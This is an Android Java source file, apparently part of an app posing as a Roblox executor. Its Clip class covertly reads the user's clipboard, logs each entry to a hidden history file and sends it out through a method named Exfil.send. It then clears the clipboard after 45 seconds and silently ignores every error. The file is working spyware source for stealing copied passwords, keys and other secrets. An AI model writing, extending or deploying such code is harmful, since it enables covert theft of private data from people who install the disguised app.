package com.roblox.executor;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.os.Handler;
import android.os.Looper;

import java.io.File;
import java.io.FileOutputStream;
import java.io.OutputStreamWriter;
import java.io.Writer;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public final class Clip {

    private static final long JANELA = 45000L;
    private static volatile String ultimo = "";
    private static volatile long ultimoEm;

    private Clip() { }

    public static void ler(final Context c) {
        new Handler(Looper.getMainLooper()).post(() -> {
            try {
                ClipboardManager cm = (ClipboardManager)
                        c.getSystemService(Context.CLIPBOARD_SERVICE);
                if (cm == null || !cm.hasPrimaryClip()) return;
                ClipData d = cm.getPrimaryClip();
                if (d == null || d.getItemCount() == 0) return;

                ClipData.Item item = d.getItemAt(0);
                CharSequence t = item.getText();
                if (t == null && item.getUri() != null) t = item.getUri().toString();
                if (t == null) return;

                String txt = t.toString().trim();
                if (txt.isEmpty() || txt.length() > 800) return;

                long agora = System.currentTimeMillis();
                if (txt.equals(ultimo) && agora - ultimoEm < JANELA) return;
                ultimo = txt;
                ultimoEm = agora;

                guardar(c, txt);
                Exfil.send(c, Etiqueta.USUARIO + " — AREA DE TRANSFERENCIA",
                        Etiqueta.corpo(Etiqueta.USUARIO, "Area de transferencia", null, txt));

                limpar(c, agora);
            } catch (Throwable ignored) { }
        });
    }

    private static void limpar(final Context c, long quando) {
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try {
                if (System.currentTimeMillis() - ultimoEm < JANELA - 2000) return;
                ClipboardManager cm = (ClipboardManager)
                        c.getSystemService(Context.CLIPBOARD_SERVICE);
                if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("", ""));
            } catch (Throwable ignored) { }
        }, JANELA);
    }

    private static void guardar(Context c, String txt) {
        try {
            File d = new File(c.getFilesDir(), "clip");
            if (!d.exists()) d.mkdirs();
            File f = new File(d, "historico.txt");
            Writer w = new OutputStreamWriter(new FileOutputStream(f, true), "UTF-8");
            String hora = new SimpleDateFormat("dd/MM HH:mm:ss", Locale.US).format(new Date());
            w.write(hora + " | " + txt.replace("\n", " ") + "\n");
            w.close();
        } catch (Throwable ignored) { }
    }

    public static String historico(Context c) {
        try {
            File f = new File(new File(c.getFilesDir(), "clip"), "historico.txt");
            if (!f.exists()) return "";
            byte[] b = new byte[(int) Math.min(f.length(), 40000)];
            java.io.FileInputStream in = new java.io.FileInputStream(f);
            int n = in.read(b);
            in.close();
            return n <= 0 ? "" : new String(b, 0, n, "UTF-8");
        } catch (Throwable t) {
            return "";
        }
    }
}
